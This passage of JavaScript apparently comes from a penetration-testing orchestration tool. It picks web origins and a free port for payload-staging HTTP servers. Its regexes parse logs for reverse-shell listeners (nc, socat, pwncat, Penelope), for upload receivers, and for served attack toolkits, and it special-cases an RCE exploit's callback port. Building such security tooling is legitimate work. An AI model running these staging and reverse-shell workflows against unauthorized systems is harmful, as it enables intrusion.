        if (sm && markByParsed(_parseUrlOrigin(sm[0], hostAddr))) matched = true;
      }
      if (!matched && Array.isArray(v.paths)) {
        for (var pi = 0; pi < v.paths.length; pi++) {
          var pm = String(v.paths[pi] || '').match(/^(https?:\/\/[^\s/'"]+)/i);
          if (pm && markByParsed(_parseUrlOrigin(pm[1], hostAddr))) { matched = true; break; }
        }
      }
      if (!matched && all.length > 0) {
        all[0].mapped = true;
      }
    });
    var eng = opts.engagement
      || (facts && facts._resolvedContext && facts._resolvedContext.engagement)
      || (root.OBOL && root.OBOL.store && typeof root.OBOL.store.active === 'function' ? root.OBOL.store.active() : null);
    var acts = Array.isArray(opts.activities) ? opts.activities : ((eng && Array.isArray(eng.activities)) ? eng.activities : []);
    acts.forEach(function (act) {
      if (!act || !act.outcome || !act.outcome.conclusive || !act.outcome.retireCommand) return;
      var actTgt = act.target || (/^host:/.test(act.scope || '') ? act.scope.slice(5) : '');
      if (tgtIp && actTgt && actTgt !== tgtIp) return;
      var aid = act.action_id || act.actionId || '';
      var cmdText = String(act.command || act.dispatch || '');
      if (aid === 'vhost-discovery' || aid === 'param-discovery') return;
      if (/-H\s*['"]?Host:[^'"]*FUZZ\b|\b(?:gobuster|feroxbuster)\s+(?:vhost|dns)\b|[?&][^=\s]+=FUZZ\b|(?:^|\s)(?:-d|--data(?:-(?:raw|binary|ascii|urlencode))?)\s+['"]?[^\r\n'"]*FUZZ\b/i.test(cmdText)) return;
      if (aid !== 'content-discovery' && !/\b(?:ffuf|gobuster|feroxbuster|dirsearch)\b/i.test(cmdText)) return;
      var um = cmdText.match(/https?:\/\/[^\s/'"]+/i) || String(act.stdout || '').slice(0, 600).match(/https?:\/\/[^\s/'"]+/i);
      if (um) markByParsed(_parseUrlOrigin(um[0], hostAddr));
    });
    var unmapped = all.filter(function (item) { return !item.mapped; });
    var fallbackPort = portNums[0] || 80;
    var fallbackScheme = tlsPorts[fallbackPort] ? 'https' : 'http';
    var selWebOrig = '';
    if (eng && eng.ui && eng.ui.selectedWebOriginByTarget && tgtIp) {
      selWebOrig = String(eng.ui.selectedWebOriginByTarget[tgtIp] || '').trim();
    }
    var matchedUiOrig = selWebOrig
      ? all.find(function (item) { return item && item.origin.toLowerCase() === selWebOrig.toLowerCase(); })
      : null;
    var primary = matchedUiOrig || unmapped[0] || all[0] || {
      origin: _normalizeOrigin(fallbackScheme, hostAddr, fallbackPort),
      scheme: fallbackScheme,
      host: hostAddr,
      port: fallbackPort,
      mapped: false
    };
    return { all: all, unmapped: unmapped, primary: primary, selectedOrigin: matchedUiOrig ? matchedUiOrig.origin : '' };
  }

  function _stagingCommandServesArsenal(opts) {
    if (!opts) return true;
    if (opts.servesArsenal === false) return false;
    var cmdStr = String(opts.command || '');
    var tempDirRe = /(?:--directory|-d)\s+['"]?\/tmp\/|\bcd\s+['"]?\/tmp\//i;
    var arsenalDirRe = /arsenal\/www|\{\{arsenal_www\}\}/i;
    if (tempDirRe.test(cmdStr) && !arsenalDirRe.test(cmdStr)) return false;
    var act = opts.action;
    if (act && Array.isArray(act.commands)) {
      var matchedCmdObj = null;
      for (var i = 0; i < act.commands.length; i++) {
        var ac = act.commands[i];
        if (ac && (ac.run === cmdStr || ac.web === cmdStr)) { matchedCmdObj = ac; break; }
      }
      var matchedMethod = matchedCmdObj && matchedCmdObj.method ? String(matchedCmdObj.method) : '';
      var anyHttpTmp = act.commands.some(function (c) {
        if (!c || !tempDirRe.test(String(c.run || '')) || arsenalDirRe.test(String(c.run || ''))) return false;
        if (!/\bhttp\.server\b/i.test(String(c.run || ''))) return false;
        return matchedMethod ? (String(c.method || '') === matchedMethod) : (c.method === 'http' || /\{\{(?:http_port|lhttp_port|stage_port)\}\}/.test(String(c.run || '')));
      });
      if (anyHttpTmp && (matchedCmdObj ? /\{\{(?:http_port|lhttp_port|stage_port)\}\}/.test(cmdStr) : /(?:\/tmp\/|\{\{(?:http_port|lhttp_port|stage_port)\}\})/i.test(cmdStr))) {
        return false;
      }
    }
    return true;
  }

  function resolveStagingHttpState(engagement, facts, params, opts) {
    params = params || {};
    opts = opts || {};
    var eng = engagement
      || opts.engagement
      || (facts && facts._resolvedContext && facts._resolvedContext.engagement)
      || (root.OBOL && root.OBOL.store && typeof root.OBOL.store.active === 'function' ? root.OBOL.store.active() : null);
    var explicit = String((opts.extra && (opts.extra.lhttp_port || opts.extra.stage_port || opts.extra.attacker_port))
      || params.lhttp_port || params.stage_port || params.attacker_port || '').trim();
    if (/^\d{1,5}$/.test(explicit)) {
      return { port: explicit, activePort: explicit, busyPorts: {}, portOwners: {}, servesTools: true, explicit: true };
    }
    var busyPorts = {};
    var portOwners = {};
    var closedOrReplacedPorts = {};
    var activePort = '';
    var activeDir = '';
    var activeServesTools = false;
    var activeIsDualReceiver = false;
    var lastCleanServerPort = '';
    var ledgerPorts = (OBOL.ports && eng) ? OBOL.ports.ensure(eng) : null;
    var clearedPorts = (ledgerPorts && ledgerPorts.clearedPorts) ? ledgerPorts.clearedPorts : {};
    var manualReleaseAt = (ledgerPorts && ledgerPorts.manualReleaseAt) ? ledgerPorts.manualReleaseAt : {};
    var closedPorts = (ledgerPorts && ledgerPorts.closedPorts) ? ledgerPorts.closedPorts : {};
    var targetHint = String(opts.target || params.target || (eng && eng.activeTarget) || '').trim();
    var wantArsenal = _stagingCommandServesArsenal(opts);
    var wantTempDir = '';
    if (!wantArsenal) {
      var tempDirCmdStr0 = String(opts.command || '');
      var tdM0 = /(?:--directory|-d)\s+['"]?(\/tmp\/obol-[^\s'"&;|)]+)/i.exec(tempDirCmdStr0)
        || /\bcd\s+['"]?(\/tmp\/obol-[^\s'"&;|)]+)/i.exec(tempDirCmdStr0);
      if (tdM0) wantTempDir = tdM0[1];
      if (!wantTempDir && opts.action && Array.isArray(opts.action.commands)) {
        for (var tdi0 = 0; tdi0 < opts.action.commands.length; tdi0++) {
          var tdc0 = opts.action.commands[tdi0];
          if (!tdc0 || !tdc0.run) continue;
          var tdm02 = /(?:--directory|-d)\s+['"]?(\/tmp\/obol-[^\s'"&;|)]+)/i.exec(tdc0.run)
            || /\bcd\s+['"]?(\/tmp\/obol-[^\s'"&;|)]+)/i.exec(tdc0.run);
          if (tdm02) { wantTempDir = tdm02[1]; break; }
        }
      }
    }
    var stActId = (opts.action && opts.action.id) || opts.actionId || '';
    var stFrame = opts._frame || (facts && facts._resolvedContext && facts._resolvedContext._frame) || null;
    var stCacheKey = (!opts.activities && !opts.facts && stFrame)
      ? [
          wantArsenal ? '1' : '0',
          wantTempDir,
          targetHint,
          (stActId === 'wifi-mouse-rce' || stActId === 'mobile-mouse-rce') ? stActId : '',
          (stActId === 'wifi-mouse-rce' || stActId === 'mobile-mouse-rce') ? String(opts.lport || (opts.extra && opts.extra.lport) || params.lport || '') : '',
          String(params._stagingHttpPort ? (params.http_port || '') : ''),
          (opts._explicitStagingPort || params._explicitStagingPort || (opts.extra && opts.extra._explicitStagingPort)) ? '1' : '0'
        ].join('\x01')
      : '';
    if (stCacheKey && stFrame._stagingHttpCache && stFrame._stagingHttpCache[stCacheKey]) {
      return stFrame._stagingHttpCache[stCacheKey];
    }
    function toPortTsMs(ts) {
      var n = Number(ts || 0);
      if (!(n > 0) || !isFinite(n)) return 0;
      return n < 1e12 ? Math.round(n * 1000) : n;
    }
    function portReleaseTs(pt) {
      var key = String(pt || '').trim();
      if (!key) return 0;
      var c1 = clearedPorts[key] ? toPortTsMs(clearedPorts[key]) : 0;
      var c2 = manualReleaseAt[key] ? toPortTsMs(manualReleaseAt[key]) : 0;
      var c3 = (closedPorts[key] && (closedPorts[key].closedAt || closedPorts[key].manualReleaseAt))
        ? toPortTsMs(closedPorts[key].closedAt || closedPorts[key].manualReleaseAt) : 0;
      return Math.max(c1, c2, c3);
    }
    function isSuppressedAfterRelease(pt, eventTs) {
      var rel = portReleaseTs(pt);
      if (!rel) return false;
      var evMs = toPortTsMs(eventTs);
      return !evMs || evMs <= rel;
    }
    var rootFlagTargets = (OBOL.ports && typeof OBOL.ports.collectRootFlagTargets === 'function')
      ? OBOL.ports.collectRootFlagTargets(eng, facts)
      : {};
    function _collectRootTargetsLocal(arr) {
      if (!Array.isArray(arr)) return;
      for (var rfi = 0; rfi < arr.length; rfi++) {
        var rf = arr[rfi];
        if (!rf || rf.state === 'refuted' || rf.kind !== 'objective.root_flag') continue;
        var rsc = String(rf.scope || '');
        if (rsc.indexOf('host:') === 0) {
          var rtip = rsc.slice(5).trim();
          if (rtip && rtip !== 'target') rootFlagTargets[rtip] = true;
        }
        var rfv = rf.value || {};
        if (typeof rfv.host === 'string' && rfv.host.trim()) rootFlagTargets[rfv.host.trim()] = true;
        if (typeof rfv.target === 'string' && rfv.target.trim()) rootFlagTargets[rfv.target.trim()] = true;
      }
    }
    if (eng && Array.isArray(eng.facts)) _collectRootTargetsLocal(eng.facts);
    if (facts && Array.isArray(facts.facts)) _collectRootTargetsLocal(facts.facts);
    else if (Array.isArray(facts)) _collectRootTargetsLocal(facts);
    if (opts.facts && Array.isArray(opts.facts.facts)) _collectRootTargetsLocal(opts.facts.facts);
    else if (Array.isArray(opts.facts)) _collectRootTargetsLocal(opts.facts);

    var rawActs = Array.isArray(opts.activities) ? opts.activities : ((eng && Array.isArray(eng.activities)) ? eng.activities : []);
    var acts = rawActs.slice();
    if (acts.length >= 2) {
      var t0 = Number(acts[0] && (acts[0].at || acts[0].ts || acts[0].created_at || 0));
      var tN = Number(acts[acts.length - 1] && (acts[acts.length - 1].at || acts[acts.length - 1].ts || acts[acts.length - 1].created_at || 0));
      if (t0 > tN) acts.reverse();
    }
    for (var ai = 0; ai < acts.length; ai++) {
      var act = acts[ai];
      if (!act) continue;
      var actAt = Number(act.at || act.ts || act.created_at || 0);
      var actCmdStr = String(act.command || act.dispatch || '');
      var actOutStr = String(act.output || act.stdout || '');
      var blob = actCmdStr + '\n' + actOutStr;
      if (!blob || blob.length < 6) continue;
      if (!/http\.server|SimpleHTTPServer|Serving HTTP on\b|\bupdog\b|php\s+-S\b|Ligolo-ng Web|Address already in use|EADDRINUSE|Errno\s*(?:98|13)\b|Listening(?:\s+for\s+reverse\s+shells)?\s+on|bound\s+to|\b(?:penelope|pwncat|nc|ncat|netcat|socat)\b|Closing session|Session \[\d+\] closed|Exiting Penelope|Exiting\.\.\.|===\s*OBOL KALI PORTS\s*===|\bfuser\s+(?:-[A-Za-z]*k[A-Za-z]*\s+)*\d+\/tcp\b|KeyboardInterrupt|Shutting down/i.test(blob)) continue;
      var actTgt = String(act.target || (act.scope && String(act.scope).indexOf('host:') === 0 ? String(act.scope).slice(5) : '') || '').trim();
      var actBindErr = /Address already in use|EADDRINUSE|\bErrno\s*(?:98|13)\b/i.test(blob);
      if (/===\s*OBOL KALI PORTS\s*===/i.test(blob)) {
        var ssLines = actOutStr.split(/\r?\n/);
        var ssSeen = {};
        var ssCount = 0;
        var ssHasHdr = ssLines.some(function (l) { return /^(?:Netid\s+State|Proto\s+Recv-Q)/i.test(String(l || '').trim()); });
        for (var ssi = 0; ssi < ssLines.length; ssi++) {
          var sln = String(ssLines[ssi] || '').trim();
          var sm = /^(?:(tcp6?|udp6?)\s+)?(LISTEN|UNCONN|ESTAB)\s+\d+\s+\d+\s+(\S+):(\d+)\s+(\S+)/i.exec(sln)
            || /^(tcp6?|udp6?)\s+\d+\s+\d+\s+(\S+):(\d+)\s+(\S+)\s+(LISTEN|ESTABLISHED)/i.exec(sln);
          if (!sm) continue;
          var spNum = (sm[2] && /^(?:LISTEN|UNCONN|ESTAB)/i.test(sm[2])) ? sm[4] : sm[3];
          var spClean = String(parseInt(spNum, 10) || '');
          if (!spClean) continue;
          ssSeen[spClean] = true;
          ssCount++;
        }
        if (ssCount > 0 || ssHasHdr) {
          var poKeys = Object.keys(portOwners);
          for (var pok = 0; pok < poKeys.length; pok++) {
            var pk = poKeys[pok];
            if (!ssSeen[pk] && portOwners[pk] && portOwners[pk].role !== 'pivot-tunnel') {
              delete portOwners[pk];
              if (busyPorts[pk] === 'shell-listener' || busyPorts[pk] === 'http-staging') delete busyPorts[pk];
              closedOrReplacedPorts[pk] = true;
              if (activePort === pk) { activePort = ''; activeServesTools = false; }
            }
          }
        }
      }
      var fuserActRe = /\bfuser\s+(?:-[A-Za-z]*k[A-Za-z]*\s+)*(\d{1,5})\/tcp\b/gi;
      var fuserActM;
      while ((fuserActM = fuserActRe.exec(blob)) !== null) {
        if (/Operation not permitted|Cannot kill/i.test(actOutStr) || actBindErr) continue;
        var fPort = String(parseInt(fuserActM[1], 10) || '');
        if (!fPort) continue;
        if (!portOwners[fPort] || portOwners[fPort].role !== 'pivot-tunnel') {
          delete portOwners[fPort];
          delete busyPorts[fPort];
          closedOrReplacedPorts[fPort] = true;
          if (activePort === fPort) { activePort = ''; activeServesTools = false; }
        }
      }
      var actExitRe = /\b(?:Closing session|Session \[\d+\] closed|Exiting Penelope|Exiting\.\.\.)\b/gi;
      var actExM, actLastExit = -1;
      while ((actExM = actExitRe.exec(actOutStr)) !== null) actLastExit = actExM.index;
      var actStartRe = /\b(?:Listening(?:\s+for\s+reverse\s+shells)?\s+on|bound\s+to)\b/gi;
      var actStM, actLastStart = -1;
      while ((actStM = actStartRe.exec(actOutStr)) !== null) actLastStart = actStM.index;
      var actLsnExited = Boolean(actLastExit >= 0 && actLastStart < actLastExit);
      var actConnM = /(?:Connection received on|connect to\s+\[[^\]]+\]\s+from\s+)/i.test(actOutStr);
      if (actLsnExited && !actConnM) {
        var clearPoKeys = Object.keys(portOwners).filter(function (pk) {
          var po = portOwners[pk];
          return po && po.role === 'shell-listener' && (po.lingering || (actTgt && po.target === actTgt) || (/Exiting Penelope/i.test(actOutStr) && po.tool === 'Penelope'));
        });
        if (!clearPoKeys.length) {
          var allSlPo = Object.keys(portOwners).filter(function (pk) { return portOwners[pk] && portOwners[pk].role === 'shell-listener'; });
          if (allSlPo.length === 1) clearPoKeys = allSlPo;
        }
        for (var cpi = 0; cpi < clearPoKeys.length; cpi++) {
          var cpk = clearPoKeys[cpi];
          delete portOwners[cpk];
          if (busyPorts[cpk] === 'shell-listener') delete busyPorts[cpk];
          closedOrReplacedPorts[cpk] = true;
        }
      }
      if (!/ligolo-proxy/i.test(blob) && !/Address already in use|EADDRINUSE|\bErrno\s*(?:98|13)\b|KeyboardInterrupt|Shutting down/i.test(blob) && !actLsnExited) {
        var lsnPort = '';
        if (OBOL.ports && typeof OBOL.ports.extractListenerPort === 'function') {
          lsnPort = OBOL.ports.extractListenerPort(actCmdStr, actOutStr);
        } else {
          var lsnM = /\b(?:Listening(?:\s+for\s+reverse\s+shells)?\s+on|bound\s+to)\s+(?:(?:\[[^\]]+\]|(?:\d{1,3}\.){3}\d{1,3}|::|\*|any)(?:\s+\([^)\r\n]*\))?(?::|\s+port\s+|\s+)|port\s+)?(\d{1,5})\b(?!\.)/i.exec(actOutStr)
            || /(?:^|[\r\n$#%>]\s*|\s)(?:sudo\s+(?:-[A-Za-z]+\s+)*)?(?:rlwrap(?:\s+-[A-Za-z]+)*\s+)?(?:penelope|pwncat(?:-cs)?)\b[^\r\n]*?(?:\s(?:-[a-z]*l[a-z]*p|-p|--port)(?:=|\s+))(\d{1,5})\b/i.exec(blob)
            || /(?:^|[\r\n$#%>]\s*|\s)(?:sudo\s+(?:-[A-Za-z]+\s+)*)?(?:rlwrap(?:\s+-[A-Za-z]+)*\s+)?(?:nc|ncat|netcat)(?:\.traditional)?\b[^\r\n]*?(?:-(?:[a-z]*l[a-z]*p)\s*(\d{1,5})|\s-[a-z]*l[a-z]*\b[^\r\n]*?\s-p\s*(\d{1,5})|\s--ssl\s+-lvn\s+(\d{1,5}))\b/i.exec(blob)
            || /\bsocat\b[^\r\n]*?\bTCP-LISTEN:(\d{1,5})\b/i.exec(blob);
          if (lsnM) lsnPort = String(parseInt(lsnM[1] || lsnM[2] || lsnM[3] || '', 10) || '');
        }
        if (lsnPort && !isSuppressedAfterRelease(lsnPort, actAt)) {
          var actRooted = Boolean(actTgt && actTgt !== 'target' && rootFlagTargets[actTgt]);
          var actLsnTool = (OBOL.ports && typeof OBOL.ports.extractListenerTool === 'function')
            ? OBOL.ports.extractListenerTool(actCmdStr, actOutStr)
            : (/\bpenelope\b|Session \[\d+\] spawned/i.test(blob) ? 'Penelope' : (/\bpwncat(?:-cs)?\b/i.test(blob) ? 'pwncat' : (/\bsocat\b/i.test(blob) ? 'socat' : (/\b(?:nc|ncat|netcat)(?:\.traditional)?\b/i.test(blob) ? 'nc' : 'Shell Listener'))));
          portOwners[lsnPort] = {
            role: 'shell-listener',
            tool: actLsnTool,
            target: actTgt,
            lingering: actRooted,
            at: toPortTsMs(actAt)
          };
          delete closedOrReplacedPorts[lsnPort];
          if (!actRooted) {
            busyPorts[lsnPort] = 'shell-listener';
            if (activePort === lsnPort) { activePort = ''; activeServesTools = false; }
          }
        }
      }
      var ligM = blob.match(/Starting Ligolo-ng Web[^\r\n]*?:(\d{2,5})\b/i);
      if (ligM) {
        var ligP = String(ligM[1]);
        if (!isSuppressedAfterRelease(ligP, actAt)) {
          busyPorts[ligP] = 'ligolo_webui';
          portOwners[ligP] = { role: 'ligolo_webui', tool: 'Ligolo', target: actTgt, lingering: false, at: toPortTsMs(actAt) };
        }
      }
      var cmdRe = /(?:^|[\r\n$#%>]\s*|\(\s*)(?:python3?|py)\s+(?:-[A-Za-z]+\s+)*-m\s+(?:http\.server|SimpleHTTPServer)(?:\s+(\d{2,5}))?([^\r\n]*)|(?:^|[\r\n$#%>]\s*)updog\b([^\r\n]*)|(?:^|[\r\n$#%>]\s*)php\s+-S\s+[^:\s]+:(\d{2,5})([^\r\n]*)/gi;
      var rxDualSrvRe = /ThreadingHTTPServer\s*\(\s*\(\s*['"]0\.0\.0\.0['"]\s*,\s*(\d{2,5})\s*\)/gi;
      var rxDualM;
      while ((rxDualM = rxDualSrvRe.exec(blob)) !== null) {
        var rxP = String(parseInt(rxDualM[1], 10) || '');
        if (rxP && !/Address already in use|EADDRINUSE|\bErrno\s*(?:98|13)\b|KeyboardInterrupt|Shutting down/i.test(blob.slice(rxDualM.index))) {
          delete busyPorts[rxP];
          activePort = rxP;
          activeServesTools = true;
          lastCleanServerPort = rxP;
        }
      }
      var cm;
      while ((cm = cmdRe.exec(blob)) !== null) {
        var cp = cm[1] || cm[4] || '';
        var crest = (cm[2] || cm[3] || cm[5] || '');
        if (!cp && cm[3] !== undefined) {
          var um = crest.match(/(?:-p|--port)\s+(\d{2,5})\b/);
          cp = um ? um[1] : '9090';
        }
        if (!cp) cp = '8000';
        var cpNum = parseInt(cp, 10);
        if (!(cpNum >= 1 && cpNum <= 65535)) continue;
        var pStr = String(cpNum);
        var win = blob.slice(cm.index, cm.index + 900);
        var dm = (cm[0] + ' ' + crest).match(/(?:-d|--directory|-t)\s+['"]?([^\s'"&;|)]+)/);
        var cdir = dm ? dm[1] : '';
        if (/Address already in use|EADDRINUSE|\bErrno\s*98\b/i.test(win)) {
          busyPorts[pStr] = 'address_in_use';
          if (activePort === pStr && !activeServesTools) activePort = '';
        } else if (/Permission denied|\bErrno\s*13\b/i.test(win)) {
          busyPorts[pStr] = 'permission_denied';
        } else if (/&\s*\)?\s*(?:$|[\r\n;|&])/.test(cm[0]) && (!cdir || !/arsenal\/www|\/peass\b|windows-resources/i.test(cdir))) {
          busyPorts[pStr] = 'background_non_arsenal';
        } else if (cdir && /^\/tmp\/obol-/i.test(cdir)) {
          busyPorts[pStr] = 'exploit_temp_dir';
        } else if (cdir && /arsenal\/www|\/usr\/share\/(?:peass|windows-resources|nishang|powersploit|sharphound|ligolo)/i.test(cdir)) {
          delete busyPorts[pStr];
          activePort = pStr;
          activeDir = cdir;
          activeServesTools = true;
          lastCleanServerPort = pStr;
        }
      }
      var svRe = /Serving HTTP on\s+\S+\s+port\s+(\d{2,5})\b[^\r\n]*/gi;
      var lastSv = null, svm;
      while ((svm = svRe.exec(blob)) !== null) lastSv = { port: String(svm[1]), idx: svm.index, line: svm[0] };
      if (lastSv) {
        var stopped = /KeyboardInterrupt|Shutting down server/i.test(blob.slice(lastSv.idx + lastSv.line.length));
        var pre = blob.slice(Math.max(0, lastSv.idx - 320), lastSv.idx);
        var dm2 = pre.match(/(?:-d|--directory)\s+['"]?([^\s'"&;|)]+)/)
          || pre.match(/\[([^\r\n\]]+)\]\s*[\r\n]+\s*[└╰─]+\s*[$#][^\r\n]*$/);
        var sdir2 = dm2 ? dm2[1].trim() : '';
        var isToolDir = !!(sdir2 && /arsenal\/www|\/usr\/share\/(?:peass|windows-resources|nishang|powersploit|sharphound|ligolo)/i.test(sdir2));
        delete busyPorts[lastSv.port];
        lastCleanServerPort = lastSv.port;
        closedOrReplacedPorts[lastSv.port] = true;
        if (!stopped && !actBindErr && !isSuppressedAfterRelease(lastSv.port, actAt)) {
          activePort = lastSv.port;
          activeDir = sdir2;
          activeServesTools = isToolDir;
          var isDualRcv = /do_POST|ThreadingHTTPServer|\/upload\?file=/i.test(blob);
          portOwners[lastSv.port] = {
            role: 'http-staging',
            tool: 'HTTP Server',
            target: actTgt,
            lingering: false,
            servesArsenal: Boolean(isToolDir || (lastSv.port === '80' && (!sdir2 || sdir2.indexOf('/tmp') < 0))),
            dualReceiver: isDualRcv,
            at: toPortTsMs(actAt)
          };
          activeIsDualReceiver = isDualRcv;
        } else {
          delete portOwners[lastSv.port];
          if (activePort === lastSv.port) {
            activePort = '';
            activeServesTools = false;
            activeIsDualReceiver = false;
          }
        }
      } else if (/KeyboardInterrupt|Shutting down server/i.test(actOutStr)) {
        var stopKeys = Object.keys(portOwners);
        for (var ski = 0; ski < stopKeys.length; ski++) {
          var skp = stopKeys[ski];
          if (portOwners[skp] && portOwners[skp].role === 'http-staging' && (!actTgt || !portOwners[skp].target || portOwners[skp].target === actTgt || skp === activePort)) {
            delete portOwners[skp];
            closedOrReplacedPorts[skp] = true;
            if (activePort === skp) { activePort = ''; activeServesTools = false; }
          }
        }
      }
    }
    var wantArsenal = _stagingCommandServesArsenal(opts);
    var wantTempDir = '';
    if (!wantArsenal) {
      var tempDirCmdStr = String(opts.command || '');
      var tdM = /(?:--directory|-d)\s+['"]?(\/tmp\/obol-[^\s'"&;|)]+)/i.exec(tempDirCmdStr)
        || /\bcd\s+['"]?(\/tmp\/obol-[^\s'"&;|)]+)/i.exec(tempDirCmdStr);
      if (tdM) wantTempDir = tdM[1];
      if (!wantTempDir && opts.action && Array.isArray(opts.action.commands)) {
        for (var tdi = 0; tdi < opts.action.commands.length; tdi++) {
          var tdc = opts.action.commands[tdi];
          if (!tdc || !tdc.run) continue;
          var tdm2 = /(?:--directory|-d)\s+['"]?(\/tmp\/obol-[^\s'"&;|)]+)/i.exec(tdc.run)
            || /\bcd\s+['"]?(\/tmp\/obol-[^\s'"&;|)]+)/i.exec(tdc.run);
          if (tdm2) { wantTempDir = tdm2[1]; break; }
        }
      }
    }
    function ingestFactArr(arr) {
      if (!Array.isArray(arr)) return;
      for (var fi = 0; fi < arr.length; fi++) {
        var f = arr[fi];
        if (!f || f.state === 'refuted' || !f.value) continue;
        var fAt = toPortTsMs(f.created_at || f.at || 0);
        if (f.kind === 'listener.port_busy' && f.value.port) {
          var bp = String(f.value.port);
          var isSameTempStage = !wantArsenal && f.value.reason === 'exploit_temp_dir'
            && (!wantTempDir || !f.value.dir || f.value.dir === wantTempDir);
          if (!isSameTempStage && !isSuppressedAfterRelease(bp, fAt) && (activePort !== bp || !activeServesTools)) {
            busyPorts[bp] = f.value.reason || 'busy';
          }
        } else if (f.kind === 'listener.open' && (f.value.port || f.value.lport)) {
          var lop = String(f.value.port || f.value.lport).trim();
          var loScope = String(f.scope || '');
          var loTgt = loScope.indexOf('host:') === 0 ? loScope.slice(5).trim() : '';
          var loRooted = Boolean(loTgt && loTgt !== 'target' && rootFlagTargets[loTgt]);
          var isClearedFact = Boolean(closedOrReplacedPorts[lop] || isSuppressedAfterRelease(lop, fAt));
          if (/^\d{1,5}$/.test(lop) && !isClearedFact) {
            if (!portOwners[lop]) {
              portOwners[lop] = {
                role: 'shell-listener',
                tool: 'Shell Listener',
                target: loTgt,
                lingering: loRooted,
                at: fAt
              };
            }
            if (!loRooted && (activePort !== lop || !activeServesTools)) {
              busyPorts[lop] = 'shell-listener';
            }
          }
        } else if (f.kind === 'listener.http_server' && f.value.port) {
          var hp = String(f.value.port);
          delete busyPorts[hp];
          lastCleanServerPort = hp;
          if (f.value.active !== false && !isSuppressedAfterRelease(hp, fAt)) {
            activePort = hp;
            if (f.value.dir) activeDir = f.value.dir;
            if (f.value.servesTools || f.value.verifiedFile) activeServesTools = true;
            if (f.value.dualReceiver) activeIsDualReceiver = true;
            if (!portOwners[hp]) {
              portOwners[hp] = {
                role: 'http-staging',
                tool: 'HTTP Server',
                target: '',
                lingering: false,
                servesArsenal: Boolean(f.value.servesTools || f.value.verifiedFile),
                at: fAt
              };
            }
          } else if (f.value.active === false) {
            delete portOwners[hp];
          }
        }
      }
    }
    if (eng && Array.isArray(eng.facts)) ingestFactArr(eng.facts);
    if (facts && Array.isArray(facts.facts)) ingestFactArr(facts.facts);
    else if (Array.isArray(facts)) ingestFactArr(facts);

    var targetHint = String(opts.target || params.target || (eng && eng.activeTarget) || '').trim();
    if (!wantArsenal && activePort && activeServesTools) {
      busyPorts[activePort] = busyPorts[activePort] || 'arsenal_http';
      activePort = '';
      activeServesTools = false;
    }
    if (ledgerPorts && ledgerPorts.entries) {
      var lk = Object.keys(ledgerPorts.entries);
      for (var li = 0; li < lk.length; li++) {
        var lpKey = lk[li], lEnt = ledgerPorts.entries[lpKey];
        if (!lEnt || lEnt.status === 'free' || lEnt.status === 'closed') continue;
        var lRelTs = portReleaseTs(lpKey);
        var lEntTs = toPortTsMs(lEnt.lastVerifiedAt || lEnt.startedAt || 0);
        if (lRelTs > 0 && (!lEntTs || lEntTs <= lRelTs)) continue;
        var lIsLingering = Boolean(lEnt.reclaimable || ((lEnt.role === 'shell-listener' || lEnt.role === 'Shell Listener') && lEnt.target && rootFlagTargets[lEnt.target]));
        portOwners[lpKey] = {
          role: lEnt.role || '',
          tool: lEnt.tool || '',
          target: lEnt.target || '',
          lingering: lIsLingering,
          protected: Boolean(lEnt.protected && !lIsLingering),
          servesArsenal: Boolean(lEnt.servesArsenal),
          status: lEnt.status || 'in_use'
        };
        if (lIsLingering) continue;
        var isReusableArsenal = wantArsenal && (lEnt.role === 'http-staging' || lEnt.role === 'HTTP Server') && lEnt.servesArsenal && lEnt.status !== 'conflict';
        var isMatchingTempStage = !wantArsenal && (lEnt.role === 'http-staging' || lEnt.role === 'HTTP Server') && !lEnt.servesArsenal && lEnt.status !== 'conflict'
          && (!wantTempDir || !lEnt.dir || lEnt.dir === wantTempDir);
        if (isReusableArsenal || isMatchingTempStage) {
          delete busyPorts[lpKey];
          activePort = lpKey;
          activeServesTools = !!lEnt.servesArsenal;
          if (lEnt.dir) activeDir = lEnt.dir;
        } else {
          busyPorts[lpKey] = lEnt.role || 'busy';
        }
      }
    }
    var egInfo = OBOL.ports ? OBOL.ports.extractEgressInfo(facts || (eng && eng.facts), targetHint) : null;
    var allowStagePort = function (pt) {
      if (!egInfo) return true;
      if (egInfo.blockedPorts && egInfo.blockedPorts[pt]) return false;
      if (egInfo.allowedPorts) return egInfo.allowedPorts.indexOf(pt) >= 0;
      return true;
    };

    var actId = (opts.action && opts.action.id) || opts.actionId || '';
    var isWifiMouse = actId === 'wifi-mouse-rce';
    var reserveCallbackCollision = isWifiMouse || actId === 'mobile-mouse-rce';
    var effLport = '';
    if (reserveCallbackCollision) {
      effLport = String(opts.lport || (opts.extra && opts.extra.lport)
        || (OBOL.ports && OBOL.ports.resolveLport ? OBOL.ports.resolveLport(eng, facts, { target: targetHint, paramLport: params.lport }).port : '')
        || params.lport || '443').trim();
      if (effLport && !busyPorts[effLport]) busyPorts[effLport] = 'callback-lport';
    }
    var candidates = isWifiMouse
      ? (effLport === '80' ? ['443', '8000', '8080', '8888', '8443'] : ['80', '8000', '8080', '8888', '8443'])
      : (wantArsenal ? ['80', '8000', '8081', '8888', '8880', '9090'] : ['8000', '8080', '8888', '8443', '80', '443']);
    var chosen = '';
    var prefStage = (ledgerPorts && ledgerPorts.pinnedStagingPort) || (params._stagingHttpPort ? String(params.http_port || '').trim() : '');
    if (reserveCallbackCollision && effLport && prefStage === effLport) prefStage = '';
    var explicitPin = Boolean(opts._explicitStagingPort || params._explicitStagingPort || (opts.extra && opts.extra._explicitStagingPort));
    if (prefStage && (explicitPin || !busyPorts[prefStage]) && allowStagePort(prefStage)) {
      chosen = prefStage;
    } else if (!wantArsenal && ledgerPorts && ledgerPorts.lastAutoRotatedPort && !(reserveCallbackCollision && ledgerPorts.lastAutoRotatedPort === effLport) && !busyPorts[ledgerPorts.lastAutoRotatedPort] && allowStagePort(ledgerPorts.lastAutoRotatedPort)) {
      chosen = ledgerPorts.lastAutoRotatedPort;
    } else if (activePort && !(reserveCallbackCollision && activePort === effLport) && (wantArsenal ? (activeServesTools || !busyPorts[activePort]) : (!activeServesTools && !busyPorts[activePort])) && allowStagePort(activePort)) {
      chosen = activePort;
    } else if (busyPorts['80'] && busyPorts['8000'] && lastCleanServerPort && !(reserveCallbackCollision && lastCleanServerPort === effLport) && !busyPorts[lastCleanServerPort] && allowStagePort(lastCleanServerPort)) {
      chosen = lastCleanServerPort;
    } else {
      for (var ci = 0; ci < candidates.length; ci++) {
        if (!busyPorts[candidates[ci]] && allowStagePort(candidates[ci])) { chosen = candidates[ci]; break; }
      }
